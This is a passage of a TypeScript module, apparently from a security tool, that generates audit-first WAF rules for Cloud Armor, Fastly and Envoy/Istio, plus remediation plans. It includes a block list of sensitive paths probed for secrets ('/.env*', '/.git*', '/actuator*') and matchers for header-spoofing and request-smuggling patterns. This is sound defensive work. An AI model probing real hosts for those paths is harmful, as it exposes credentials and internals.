  const hclDesc = escapeHclString(
    `[TEMPORARY MITIGATION TTL ${ttlDays}d] ${ATTACK_CLASS_METADATA[attackClass].label}`
  );
  const hclRateLimitLines: string[] = spec.isRateLimit
    ? [
        '    rate_limit_options {',
        '      conform_action = "allow"',
        '      exceed_action  = "deny(429)"',
        '      enforce_on_key = "IP"',
        '      rate_limit_threshold {',
        '        count        = 20',
        '        interval_sec = 60',
        '      }',
        '    }',
      ]
    : [];
  const terraformSnippet = [
    `resource "google_compute_security_policy" "${hclName.replace(/[^A-Za-z0-9_]/g, '_')}" {`,
    `  name        = "${hclName}"`,
    `  description = "${hclDesc}"`,
    '',
    '  rule {',
    `    action      = "${yamlAction}"`,
    '    priority    = 1000',
    '    preview     = true # Audit-first staging; set preview = false after 24-72h Cloud Logging review',
    `    description = "${hclDesc}"`,
    '    match {',
    '      expr {',
    `        expression = "${hclCel}"`,
    '      }',
    '    }',
    ...hclRateLimitLines,
    '  }',
    '}',
  ].join('\n');

  return {
    provider: 'cloud_armor',
    provider_label: 'Google Cloud Armor',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: celExpr,
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: auditExpr,
    enforce_expression: enforceExpr,
    terraform_snippet: terraformSnippet,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [...coverageGaps],
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Set preview = true on the Google Cloud Armor security policy rule (or delete priority 1000 rule) to stop blocking immediately while keeping logs.',
    recommended_ttl_days: ttlDays,
  };
}

function buildFastlyRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('fastly', attackClass, context);
  const vclRuleName = escapeVclString(ruleName);
  const slug = ATTACK_CLASS_METADATA[attackClass].shortSlug.replace(/[^a-z0-9]/g, '_');
  const includeRouteInPrefix = attackClass !== 'sensitive_endpoint_exposure' && !spec.isRateLimit;
  const scopePrefix = buildFastlyScopePrefix(context, includeRouteInPrefix);

  let coreCondition: string;
  let auditRecvBody: string;
  let enforceRecvBody: string;
  let auditAction: string;
  let enforceAction: string;

  if (spec.isRateLimit) {
    const rcName = `panoptes_rc_${slug}`;
    const pbName = `panoptes_pb_${slug}`;
    const scopeGuard =
      scopePrefix.length > 0
        ? `${scopePrefix.join(' && ')} && (${spec.fastlyVclCondition})`
        : spec.fastlyVclCondition;
    const rateExpr = `ratelimit.check_rate(client.ip, ${rcName}, 1, 60, 20, ${pbName}, 10m)`;
    coreCondition = `(${scopeGuard}) && ${rateExpr}`;
    auditAction = 'std.log + audit header';
    enforceAction = 'error 429';
    auditRecvBody = [
      `  # Temporary mitigation (TTL ${ttlDays}d) - Fastly VCL audit-first mode`,
      `  # Declare in init VCL: ratecounter ${rcName} {} penaltybox ${pbName} {}`,
      `  if (${coreCondition}) {`,
      `    set req.http.X-Panoptes-Mitigation-Audit = "${vclRuleName}";`,
      `    std.log("panoptes_waf_audit: rule=${vclRuleName} class=${attackClass} mode=audit_only ttl=${ttlDays}d");`,
      '  }',
    ].join('\n');
    enforceRecvBody = [
      `  # Temporary mitigation (TTL ${ttlDays}d) - Fastly VCL enforcing mode`,
      `  # Declare in init VCL: ratecounter ${rcName} {} penaltybox ${pbName} {}`,
      `  if (${coreCondition}) {`,
      `    std.log("panoptes_waf_enforce: rule=${vclRuleName} class=${attackClass} mode=enforcing ttl=${ttlDays}d");`,
      '    error 429 "Too Many Requests";',
      '  }',
    ].join('\n');
  } else {
    coreCondition =
      scopePrefix.length > 0
        ? `(${scopePrefix.join(' && ')} && (${spec.fastlyVclCondition}))`
        : spec.fastlyVclCondition;
    auditAction = 'std.log + audit header';
    enforceAction = 'error 403';
    auditRecvBody = [
      `  # Temporary mitigation (TTL ${ttlDays}d) - Fastly VCL audit-first mode`,
      `  if (${coreCondition}) {`,
      `    set req.http.X-Panoptes-Mitigation-Audit = "${vclRuleName}";`,
      `    std.log("panoptes_waf_audit: rule=${vclRuleName} class=${attackClass} mode=audit_only ttl=${ttlDays}d");`,
      '  }',
    ].join('\n');
    enforceRecvBody = [
      `  # Temporary mitigation (TTL ${ttlDays}d) - Fastly VCL enforcing mode`,
      `  if (${coreCondition}) {`,
      `    std.log("panoptes_waf_enforce: rule=${vclRuleName} class=${attackClass} mode=enforcing ttl=${ttlDays}d");`,
      '    error 403 "Forbidden";',
      '  }',
    ].join('\n');
  }

  const auditExpression = ['sub vcl_recv {', auditRecvBody, '}'].join('\n');
  const enforceExpression = ['sub vcl_recv {', enforceRecvBody, '}'].join('\n');

  const hclName = escapeHclString(ruleName);
  const hclResourceId = hclName.replace(/[^A-Za-z0-9_]/g, '_');
  const hclSnippetBody = escapeHclHeredoc(auditRecvBody, 'VCL')
    .split('\n')
    .map((line) => `    ${line}`)
    .join('\n');

  const terraformSnippet = [
    `resource "fastly_service_vcl" "${hclResourceId}" {`,
    `  name = "${hclName}"`,
    '',
    '  snippet {',
    `    name     = "${hclName}"`,
    '    type     = "recv"',
    '    priority = 100',
    `    # Audit-first staging; switch body to enforcing (${enforceAction}) after 24-72h log review`,
    '    content  = <<-VCL',
    hclSnippetBody,
    '    VCL',
    '  }',
    '}',
  ].join('\n');

  const fastlyCoverageGaps = spec.fastlyBodyBlind
    ? [
        ...coverageGaps,
        'Fastly VCL vcl_recv inspects URI, query string, and headers only; request body inspection requires Fastly Next-Gen WAF or Compute.',
      ]
    : [...coverageGaps];

  return {
    provider: 'fastly',
    provider_label: 'Fastly VCL / Edge',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: coreCondition,
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: auditExpression,
    enforce_expression: enforceExpression,
    terraform_snippet: terraformSnippet,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: fastlyCoverageGaps,
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Replace the Fastly VCL snippet error 403/429 directive with std.log audit mode (or deactivate the snippet version) and activate the previous Fastly service version.',
    recommended_ttl_days: ttlDays,
  };
}

function buildEnvoyLuaLines(
  mode: 'audit' | 'enforce',
  ruleName: string,
  attackClass: WafAttackClass,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  ttlDays: number
): string[] {
  const luaRule = escapeLuaString(ruleName);
  const luaHost = context.hostname ? escapeLuaString(context.hostname) : null;
  const luaMethod = context.http_method ? escapeLuaString(context.http_method) : null;
  const luaRoute =
    context.route_path && attackClass !== 'sensitive_endpoint_exposure'
      ? escapeLuaString(context.route_path.toLowerCase())
      : null;

  const lines: string[] = [
    `-- Temporary mitigation (TTL ${ttlDays}d) - Envoy Lua ${mode === 'audit' ? 'audit-first' : 'enforcing'} mode`,
    'local function url_decode(s)',
    '  if not s then return "" end',
    '  return (string.gsub(s, "%%(%x%x)", function(h) return string.char(tonumber(h, 16)) end))',
    'end',
    'local function query_decode(s)',
    '  if not s then return "" end',
    '  return url_decode((string.gsub(s, "%+", " ")))',
    'end',
    'function envoy_on_request(request_handle)',
    '  local hdrs = request_handle:headers()',
    '  local raw_path = hdrs:get(":path") or ""',
    '  local raw_path_lower = string.lower(raw_path)',
    '  local q_idx = string.find(raw_path, "?", 1, true)',
    '  local raw_uri_path = q_idx and string.sub(raw_path, 1, q_idx - 1) or raw_path',
    '  local raw_query = q_idx and string.sub(raw_path, q_idx + 1) or ""',
    '  local raw_query_lower = string.lower(raw_query)',
    '  local decoded_uri_path = string.lower(url_decode(raw_uri_path))',
    '  local decoded_query = string.lower(query_decode(raw_query))',
    '  local decoded_path = raw_query ~= "" and (decoded_uri_path .. "?" .. decoded_query) or decoded_uri_path',
    '  local method = string.upper(hdrs:get(":method") or "")',
    '  local host = string.lower(hdrs:get(":authority") or "")',
  ];

  if (luaHost) {
    lines.push(`  if host ~= "${luaHost}" then return end`);
  }
  if (luaMethod) {
    lines.push(`  if method ~= "${luaMethod}" then return end`);
  }
  if (luaRoute) {
    lines.push(
      `  if string.sub(decoded_uri_path, 1, ${luaRoute.length}) ~= "${luaRoute}" then return end`
    );
  }

  lines.push('  local matched = false');

  if (spec.envoyLuaInspectBody) {
    lines.push('  local body_buf = request_handle:body()');
    lines.push(
      '  local body_raw = body_buf and body_buf:getBytes(0, math.min(body_buf:length(), 65536)) or ""'
    );
    lines.push('  local ct_lower = string.lower(hdrs:get("content-type") or "")');
    lines.push(
      '  local body_lower = string.find(ct_lower, "application/x-www-form-urlencoded", 1, true) ~= nil and string.lower(query_decode(body_raw)) or string.lower(url_decode(body_raw))'
    );
  }

  if (spec.envoyLuaMaxBodyBytes !== undefined) {
    lines.push(
      `  if body_buf and body_buf:length() > ${spec.envoyLuaMaxBodyBytes} then matched = true end`
    );
  }

  if (spec.envoyLuaMarkers.length > 0) {
    const markerList = spec.envoyLuaMarkers
      .map((m) => `"${escapeLuaString(m.toLowerCase())}"`)
      .join(', ');
    lines.push(`  local markers = {${markerList}}`);
    if (attackClass === 'sensitive_endpoint_exposure') {
      lines.push('  for _, m in ipairs(markers) do');
      lines.push(
        '    if string.sub(decoded_uri_path, 1, string.len(m)) == m then matched = true; break end'
      );
      lines.push('  end');
    } else {
      const haystackParts = ['decoded_path'];
      if (attackClass === 'crlf_header_smuggling' || attackClass === 'cve_http_virtual_patch') {
        haystackParts.push('raw_path_lower');
      }
      if (spec.envoyLuaInspectBody) haystackParts.push('body_lower');
      if (spec.envoyLuaInspectUserAgent) {
        lines.push('  local ua_lower = string.lower(hdrs:get("user-agent") or "")');
        haystackParts.push('ua_lower');
      }
      lines.push(`  local haystack = ${haystackParts.join(' .. " " .. ')}`);
      if (
        context.parameter_name &&
        (attackClass === 'sql_injection' ||
          attackClass === 'cross_site_scripting' ||
          attackClass === 'ssrf')
      ) {
        const luaParam = escapeLuaString(`${context.parameter_name.toLowerCase()}=`);
        lines.push(
          `  local check_markers = string.find(raw_query_lower, "${luaParam}", 1, true) ~= nil or ${spec.envoyLuaInspectBody ? 'string.len(body_lower) > 0' : 'false'}`
        );
        lines.push('  if check_markers then');
        lines.push('    for _, m in ipairs(markers) do');
        lines.push(
          '      if string.find(haystack, m, 1, true) ~= nil then matched = true; break end'
        );
        lines.push('    end');
        lines.push('  end');
      } else {
        lines.push('  for _, m in ipairs(markers) do');
        lines.push(
          '    if string.find(haystack, m, 1, true) ~= nil then matched = true; break end'
        );
        lines.push('  end');
      }
    }
  }

  if (spec.envoyLuaCheckAuthHeaders) {
    const spoofHdr = escapeLuaString((spec.envoyRbacHeaderName ?? 'x-original-url').toLowerCase());
    lines.push(
      `  if (hdrs:get("${spoofHdr}") ~= nil) or (hdrs:get("x-rewrite-url") ~= nil) or (hdrs:get("authorization") == nil and hdrs:get("cookie") == nil) then matched = true end`
    );
  }

  if (spec.envoyLuaExpectedOrigin) {
    const luaOrigin = escapeLuaString(spec.envoyLuaExpectedOrigin);
    lines.push('  local origin = string.lower(hdrs:get("origin") or "")');
    lines.push(
      `  if (method == "POST" or method == "PUT" or method == "PATCH" or method == "DELETE") and origin ~= "" and origin ~= "${luaOrigin}" then matched = true end`
    );
  }

  if (attackClass === 'crlf_header_smuggling') {
    lines.push(
      '  if hdrs:get("transfer-encoding") ~= nil and hdrs:get("content-length") ~= nil then matched = true end'
    );
  }

  if (attackClass === 'cve_http_virtual_patch' && spec.envoyRbacHeaderName) {
    const cveHdr = escapeLuaString(spec.envoyRbacHeaderName.toLowerCase());
    if (spec.envoyRbacHeaderName === 'content-type' && context.content_type) {
      const luaCt = escapeLuaString(context.content_type.toLowerCase());
      lines.push(
        `  if string.find(string.lower(hdrs:get("content-type") or ""), "${luaCt}", 1, true) ~= nil then matched = true end`
      );
    } else {
      lines.push(`  if hdrs:get("${cveHdr}") ~= nil then matched = true end`);
    }
  }

  lines.push('  if matched then');
  if (mode === 'audit') {
    lines.push(`    hdrs:add("x-panoptes-mitigation-audit", "${luaRule}")`);
    lines.push(
      `    request_handle:logWarn("panoptes_waf_audit: rule=${luaRule} class=${attackClass} mode=audit_only ttl=${ttlDays}d")`
    );
  } else {
    lines.push(
      `    request_handle:logWarn("panoptes_waf_enforce: rule=${luaRule} class=${attackClass} mode=enforcing ttl=${ttlDays}d")`
    );
    lines.push('    request_handle:respond({[":status"] = "403"}, "Forbidden")');
  }
  lines.push('  end');
  lines.push('end');

  return lines;
}

function buildEnvoyRbacPolicyYaml(
  mode: 'audit' | 'enforce',
  ruleName: string,
  attackClass: WafAttackClass,
  spec: AttackSignatureSpec,
  context: WafExtractedContext
): string[] {
  const yamlRule = escapeEnvoyYamlString(ruleName);
  const ruleBlockKey = mode === 'audit' ? 'shadow_rules' : 'rules';
  const permissions: string[] = [];

  if (context.hostname) {
    permissions.push(
      '                  - header:',
      '                      name: ":authority"',
      `                      exact_match: "${escapeEnvoyYamlString(context.hostname)}"`
    );
  }
  if (context.http_method) {
    permissions.push(
      '                  - header:',
      '                      name: ":method"',
      `                      exact_match: "${escapeEnvoyYamlString(context.http_method)}"`
    );
  }
  if (context.route_path && attackClass !== 'sensitive_endpoint_exposure') {
    permissions.push(
      '                  - header:',
      '                      name: ":path"',
      `                      prefix_match: "${escapeEnvoyYamlString(context.route_path)}"`
    );
  }
  if (spec.envoyRbacPathRegex) {
    permissions.push(
      '                  - header:',
      '                      name: ":path"',
      '                      safe_regex_match:',
      '                        google_re2: {}',
      `                        regex: "${escapeEnvoyYamlString(spec.envoyRbacPathRegex)}"`
    );
  }
  if (spec.envoyRbacHeaderName && spec.envoyRbacHeaderRegex) {
    if (attackClass === 'cors_csrf_guard' && spec.envoyLuaExpectedOrigin) {
      permissions.push(
        '                  - header:',
        '                      name: ":method"',
        '                      safe_regex_match:',
        '                        google_re2: {}',
        '                        regex: "^(POST|PUT|PATCH|DELETE)$"',
        '                  - header:',
        '                      name: "origin"',
        '                      present_match: true',
        '                  - not_rule:',
        '                      header:',
        '                        name: "origin"',
        `                        exact_match: "${escapeEnvoyYamlString(spec.envoyLuaExpectedOrigin)}"`
      );
    } else {
      permissions.push(
        '                  - header:',
        `                      name: "${escapeEnvoyYamlString(spec.envoyRbacHeaderName.toLowerCase())}"`,
        '                      safe_regex_match:',
        '                        google_re2: {}',
        `                        regex: "${escapeEnvoyYamlString(spec.envoyRbacHeaderRegex)}"`
      );
    }
  }

  if (permissions.length === 0) {
    return [];
  }

  return [
    '  - name: envoy.filters.http.rbac',
    '    typed_config:',
    '      "@type": type.googleapis.com/envoy.extensions.filters.http.rbac.v3.RBAC',
    ...(mode === 'audit' ? ['      shadow_rules_stat_prefix: "panoptes_audit_"'] : []),
    `      ${ruleBlockKey}:`,
    '        action: DENY',
    '        policies:',
    `          "${yamlRule}":`,
    '            permissions:',
    '              - and_rules:',
    '                  rules:',
    ...permissions,
    '            principals:',
    '              - any: true',
  ];
}

function buildEnvoyRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('envoy', attackClass, context);
  const yamlRule = escapeEnvoyYamlString(ruleName);
  const k8sName = ruleName
    .toLowerCase()
    .replace(/[^a-z0-9-]+/g, '-')
    .replace(/^-+|-+$/g, '')
    .slice(0, 63);

  let auditAction: string;
  let enforceAction: string;
  let auditExpression: string;
  let enforceExpression: string;
  let istioSnippet: string;
  let coreExpression: string;

  if (spec.envoyStrategy === 'local_ratelimit') {
    const targetRoute = context.route_path ?? '/login';
    const yamlRoute = escapeEnvoyYamlString(targetRoute);
    const statPrefix = escapeEnvoyYamlString(k8sName.replaceAll('-', '_'));
    const vhostDomain = context.hostname ? escapeEnvoyYamlString(context.hostname) : '*';
    const routeMatchHeaderLines: string[] = context.http_method
      ? [
          '            headers:',
          '              - name: ":method"',
          '                string_match:',
          `                  exact: "${escapeEnvoyYamlString(context.http_method)}"`,
        ]
      : [];
    auditAction = 'local_ratelimit shadow (0% enforced)';
    enforceAction = 'envoy deny 429 (local_ratelimit)';
    coreExpression = `envoy.filters.http.local_ratelimit (${targetScope}) per-IP 20req/60s`;

    const buildRateYaml = (mode: 'audit' | 'enforce'): string =>
      [
        `# Temporary mitigation (TTL ${ttlDays}d) - Envoy local_ratelimit ${mode === 'audit' ? 'audit-first shadow' : 'enforcing 429'} mode`,
        `# Scoped to domain="${vhostDomain}", route prefix="${yamlRoute}"${context.http_method ? `, method="${escapeEnvoyYamlString(context.http_method)}"` : ''} with per-client-IP remote_address descriptor`,
        'http_filters:',
        '  - name: envoy.filters.http.local_ratelimit',
        '    typed_config:',
        '      "@type": type.googleapis.com/envoy.extensions.filters.http.local_ratelimit.v3.LocalRateLimit',
        '      stat_prefix: "http_local_rate_limiter"',
        'route_config:',
        '  virtual_hosts:',
        '    - name: "panoptes_temp_vhost"',
        `      domains: ["${vhostDomain}"]`,
        '      routes:',
        '        - match:',
        `            prefix: "${yamlRoute}"`,
        ...routeMatchHeaderLines,
        '          route:',
        '            cluster: app_upstream',
        '            rate_limits:',
        '              - actions:',
        '                  - remote_address: {}',
        '          typed_per_filter_config:',
        '            envoy.filters.http.local_ratelimit:',
        '              "@type": type.googleapis.com/envoy.extensions.filters.http.local_ratelimit.v3.LocalRateLimit',
        `              stat_prefix: "${statPrefix}"`,
        '              always_consume_default_token_bucket: false',
        '              token_bucket:',
        '                max_tokens: 10000',
        '                tokens_per_fill: 10000',
        '                fill_interval: 60s',
        '              descriptors:',
        '                - entries:',
        '                    - key: "remote_address"',
        '                  token_bucket:',
        '                    max_tokens: 20',
        '                    tokens_per_fill: 20',
        '                    fill_interval: 60s',
        '              status:',
        '                code: TooManyRequests',
        '              filter_enabled:',
        `                runtime_key: "${yamlRule}.enabled"`,
        '                default_value:',
        '                  numerator: 100',
        '                  denominator: HUNDRED',
        '              filter_enforced:',
        `                runtime_key: "${yamlRule}.enforced"`,
        '                default_value:',
        `                  numerator: ${mode === 'audit' ? 0 : 100}`,
        '                  denominator: HUNDRED',
        ...(mode === 'audit'
          ? [
              '              response_headers_to_add:',
              '                - append_action: OVERWRITE_IF_EXISTS_OR_ADD',
              '                  header:',
              '                    key: "x-panoptes-mitigation-audit"',
              `                    value: "${yamlRule}"`,
            ]
          : []),
      ].join('\n');

    auditExpression = buildRateYaml('audit');
    enforceExpression = buildRateYaml('enforce');
    istioSnippet = [
      'apiVersion: networking.istio.io/v1alpha3',
      'kind: EnvoyFilter',
      'metadata:',
      `  name: "${escapeEnvoyYamlString(k8sName)}"`,
      '  namespace: istio-system',
      '  annotations:',
      '    panoptes.io/classification: "temporary_mitigation"',
      `    panoptes.io/ttl-days: "${ttlDays}"`,
      'spec:',
      '  configPatches:',
      '    - applyTo: HTTP_FILTER',
      '      match:',
      '        context: GATEWAY',
      '        listener:',
      '          filterChain:',
      '            filter:',
      '              name: "envoy.filters.network.http_connection_manager"',
      '              subFilter:',
      '                name: "envoy.filters.http.router"',
      '      patch:',
      '        operation: INSERT_BEFORE',
      '        value:',
      '          name: envoy.filters.http.local_ratelimit',
      '          typed_config:',
      '            "@type": type.googleapis.com/envoy.extensions.filters.http.local_ratelimit.v3.LocalRateLimit',
      '            stat_prefix: "http_local_rate_limiter"',
      '    - applyTo: HTTP_ROUTE',
      '      match:',
      '        context: GATEWAY',
      '        routeConfiguration:',
      '          vhost:',
      ...(context.hostname ? [`            name: "${vhostDomain}:443"`] : []),
      '            route:',
      '              action: ANY',
      '      patch:',
      '        operation: MERGE',
      '        value:',
      '          match:',
      `            prefix: "${yamlRoute}"`,
      ...routeMatchHeaderLines,
      '          route:',
      '            rate_limits:',
      '              - actions:',
      '                  - remote_address: {}',
      '          typed_per_filter_config:',
      '            envoy.filters.http.local_ratelimit:',
      '              "@type": type.googleapis.com/envoy.extensions.filters.http.local_ratelimit.v3.LocalRateLimit',
      `              stat_prefix: "${statPrefix}"`,
      '              always_consume_default_token_bucket: false',
      '              token_bucket:',
      '                max_tokens: 10000',
      '                tokens_per_fill: 10000',
      '                fill_interval: 60s',
      '              descriptors:',
      '                - entries:',
      '                    - key: "remote_address"',
      '                  token_bucket:',
      '                    max_tokens: 20',
      '                    tokens_per_fill: 20',
      '                    fill_interval: 60s',
      '              status:',
      '                code: TooManyRequests',
      '              filter_enabled:',
      `                runtime_key: "${yamlRule}.enabled"`,
      '                default_value:',
      '                  numerator: 100',
      '                  denominator: HUNDRED',
      '              filter_enforced:',
      '                # Audit-first staging; set numerator: 100 after 24-72h review',
      `                runtime_key: "${yamlRule}.enforced"`,
      '                default_value:',
      '                  numerator: 0',
      '                  denominator: HUNDRED',
    ].join('\n');
  } else {
    const auditLuaLines = buildEnvoyLuaLines(
      'audit',
      ruleName,
      attackClass,
      spec,
      context,
      ttlDays
    );
    const enforceLuaLines = buildEnvoyLuaLines(
      'enforce',
      ruleName,
      attackClass,
      spec,
      context,
      ttlDays
    );
    const auditRbacLines =
      spec.envoyStrategy === 'rbac_and_lua'
        ? buildEnvoyRbacPolicyYaml('audit', ruleName, attackClass, spec, context)
        : [];
    const enforceRbacLines =
      spec.envoyStrategy === 'rbac_and_lua'
        ? buildEnvoyRbacPolicyYaml('enforce', ruleName, attackClass, spec, context)
        : [];

    auditAction =
      auditRbacLines.length > 0
        ? 'rbac shadow_rules + lua audit header'
        : 'lua audit header + logWarn';
    enforceAction = enforceRbacLines.length > 0 ? 'envoy rbac/lua deny 403' : 'envoy lua deny 403';
    coreExpression =
      spec.envoyStrategy === 'rbac_and_lua'
        ? `envoy.filters.http.rbac + envoy.filters.http.lua (${targetScope})`
        : `envoy.filters.http.lua (${targetScope}; markers=${spec.envoyLuaMarkers.length})`;

    const renderEnvoyHttpFilters = (
      mode: 'audit' | 'enforce',
      rbacLines: string[],
      luaLines: string[]
    ): string =>
      [
        `# Temporary mitigation (TTL ${ttlDays}d) - Envoy HTTP filter (${mode === 'audit' ? 'audit-first shadow/log' : 'enforcing 403'})`,
        'http_filters:',
        ...rbacLines,
        '  - name: envoy.filters.http.lua',
        '    typed_config:',
        '      "@type": type.googleapis.com/envoy.extensions.filters.http.lua.v3.Lua',
        '      default_source_code:',
        '        inline_string: |',
        ...luaLines.map((line) => `          ${line}`),
      ].join('\n');

    auditExpression = renderEnvoyHttpFilters('audit', auditRbacLines, auditLuaLines);
    enforceExpression = renderEnvoyHttpFilters('enforce', enforceRbacLines, enforceLuaLines);

    if (spec.envoyIstioKind === 'AuthorizationPolicy') {
      const toOpLines: string[] = [];
      if (context.hostname) {
        toOpLines.push(`            hosts: ["${escapeEnvoyYamlString(context.hostname)}"]`);
      }
      if (context.http_method) {
        toOpLines.push(`            methods: ["${escapeEnvoyYamlString(context.http_method)}"]`);
      } else if (attackClass === 'cors_csrf_guard') {
        toOpLines.push('            methods: ["POST", "PUT", "PATCH", "DELETE"]');
      }
      if (context.route_path) {
        toOpLines.push(`            paths: ["${escapeEnvoyYamlString(context.route_path)}*"]`);
      } else if (attackClass === 'sensitive_endpoint_exposure') {
        toOpLines.push(
          '            paths: ["/.env*", "/.git*", "/actuator*", "/swagger*", "/api-docs*", "/debug*", "/metrics*", "/pprof*"]'
        );
      }

      const whenLines: string[] = [];
      if (attackClass === 'cors_csrf_guard' && spec.envoyLuaExpectedOrigin) {
        whenLines.push(
          '      when:',
          '        - key: request.headers[origin]',
          '          values: ["*"]',
          `          notValues: ["${escapeEnvoyYamlString(spec.envoyLuaExpectedOrigin)}"]`
        );
      } else if (spec.envoyRbacHeaderName) {
        const hdrName = escapeEnvoyYamlString(spec.envoyRbacHeaderName.toLowerCase());
        const hdrVal =
          spec.envoyRbacHeaderName === 'content-type' && context.content_type
            ? `*${escapeEnvoyYamlString(context.content_type.toLowerCase())}*`
            : '*';
        whenLines.push(
          '      when:',
          `        - key: request.headers[${hdrName}]`,
          `          values: ["${hdrVal}"]`
        );
      }

      istioSnippet = [
        'apiVersion: security.istio.io/v1',
        'kind: AuthorizationPolicy',
        'metadata:',
        `  name: "${escapeEnvoyYamlString(k8sName)}"`,
        '  namespace: istio-system',
        '  annotations:',
        '    panoptes.io/classification: "temporary_mitigation"',
        `    panoptes.io/ttl-days: "${ttlDays}"`,
        'spec:',
        '  # Audit-first staging; change action from AUDIT to DENY after 24-72h review',
        '  action: AUDIT',
        '  rules:',
        '    - to:',
        '        - operation:',
        ...(toOpLines.length > 0 ? toOpLines : ['            paths: ["/*"]']),
        ...whenLines,
      ].join('\n');
    } else {
      istioSnippet = [
        'apiVersion: networking.istio.io/v1alpha3',
        'kind: EnvoyFilter',
        'metadata:',
        `  name: "${escapeEnvoyYamlString(k8sName)}"`,
        '  namespace: istio-system',
        '  annotations:',
        '    panoptes.io/classification: "temporary_mitigation"',
        `    panoptes.io/ttl-days: "${ttlDays}"`,
        'spec:',
        '  configPatches:',
        '    - applyTo: HTTP_FILTER',
        '      match:',
        '        context: GATEWAY',
        '        listener:',
        '          filterChain:',
        '            filter:',
        '              name: "envoy.filters.network.http_connection_manager"',
        '      patch:',
        '        operation: INSERT_BEFORE',
        '        value:',
        '          name: envoy.filters.http.lua',
        '          typed_config:',
        '            "@type": type.googleapis.com/envoy.extensions.filters.http.lua.v3.Lua',
        '            # Audit-first staging; swap inline_string to enforcing Lua (403) after 24-72h review',
        '            default_source_code:',
        '              inline_string: |',
        ...auditLuaLines.map((line) => `                ${line}`),
      ].join('\n');
    }
  }

  return {
    provider: 'envoy',
    provider_label: 'Envoy / Istio Service Mesh',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: coreExpression,
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: auditExpression,
    enforce_expression: enforceExpression,
    terraform_snippet: istioSnippet,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [
      ...coverageGaps,
      'Envoy path matching requires HttpConnectionManager normalize_path: true and merge_slashes: true to resist dot-segment or double-slash path evasion.',
    ],
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Switch the Envoy RBAC filter back to shadow_rules / Lua audit header (or delete the Istio AuthorizationPolicy / EnvoyFilter) and verify ingress health immediately.',
    recommended_ttl_days: ttlDays,
  };
}

// ---------------------------------------------------------------------------
// Root-Cause Remediation Follow-Up Blueprint Builder
// ---------------------------------------------------------------------------

function buildRecommendedFollowup(
  finding: WafFindingInput,
  severity: Severity,
  applicability: WafApplicabilityAssessment,
  context: WafExtractedContext
): RecommendedFollowupBlueprint {
  const dueDays = recommendedFollowupDueDaysForSeverity(severity);
  const priority = defaultFollowupPriorityForSeverity(severity);
  const cleanTitle = sanitizeAsciiSingleLine(unwrapText(finding.title) || finding.rule_id, 140);
  const locationLabel =
    context.route_path ?? context.source_file ?? finding.asset_key ?? finding.rule_id;
  const cleanLocation = sanitizeAsciiSingleLine(locationLabel, 120);

  if (applicability.waf_applicable && applicability.attack_class) {
    const meta = ATTACK_CLASS_METADATA[applicability.attack_class];
    const cveNote = context.cve_id ? ` (${context.cve_id})` : '';
    const pkgNote = context.package_name ? ` in package '${context.package_name}'` : '';
    return {
      title: sanitizeAsciiSingleLine(
        `Root-cause fix: ${meta.label}${cveNote} on ${cleanLocation}`,
        300
      ),
      remediation_kind: meta.remediationKind,
      root_cause_summary: sanitizeAsciiSingleLine(
        `${meta.rootCauseTemplate} Triggered by ${finding.rule_id}${pkgNote} (${cleanTitle}). A WAF rule is a temporary edge mitigation only and does not fix this defect.`,
        4000
      ),
      fix_plan: sanitizeAsciiSingleLine(
        `${meta.fixPlanTemplate} Target scope: ${cleanLocation}. Track PR/ticket reference and retire the temporary WAF rule after verification.`,
        8000
      ),
      verification_criteria: sanitizeAsciiSingleLine(meta.verificationTemplate, 4000),
      recommended_due_days: dueDays,
      priority,
      waf_cleanup_required: true,
    };
  }

  // Non-WAF-applicable findings still get a concrete, tailored root-cause Remediation Follow-Up blueprint!
  switch (applicability.non_waf_category) {
    case 'leaked_secret':
      return {
        title: sanitizeAsciiSingleLine(`Rotate and revoke exposed secret: ${cleanTitle}`, 300),
        remediation_kind: 'secret_rotation',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Credential or secret material was detected by ${finding.rule_id} (${cleanLocation}). An HTTP WAF cannot protect exposed credentials.`,
          4000
        ),
        fix_plan: sanitizeAsciiSingleLine(
          '1. Immediately revoke and rotate the exposed credential at the issuing provider. 2. Audit provider access logs for unauthorized usage during the exposure window. 3. Remove the secret from source/configuration, move to a secret manager, and scrub Git history if exposed in commits.',
          8000
        ),
        verification_criteria: sanitizeAsciiSingleLine(
          'Confirm old credential is revoked, new secret is stored outside source control, and Panoptes secret scan (`gitleaks`/`kingfisher`) returns zero active matches.',
          4000
        ),
        recommended_due_days: Math.min(dueDays, 7),
        priority: severity === 'critical' || severity === 'high' ? 'p0_immediate' : priority,
        waf_cleanup_required: false,
      };

    case 'pqc_crypto':
      return {
        title: sanitizeAsciiSingleLine(`Cryptographic / PQC upgrade: ${cleanTitle}`, 300),
        remediation_kind: 'architecture_change',
        root_cause_summary: sanitizeAsciiSingleLine(
          `Weak or non-PQC cryptographic primitive detected by ${finding.rule_id} (${cleanLocation}). Edge WAF rules cannot upgrade key lengths or at-rest/PQC cryptography.`,
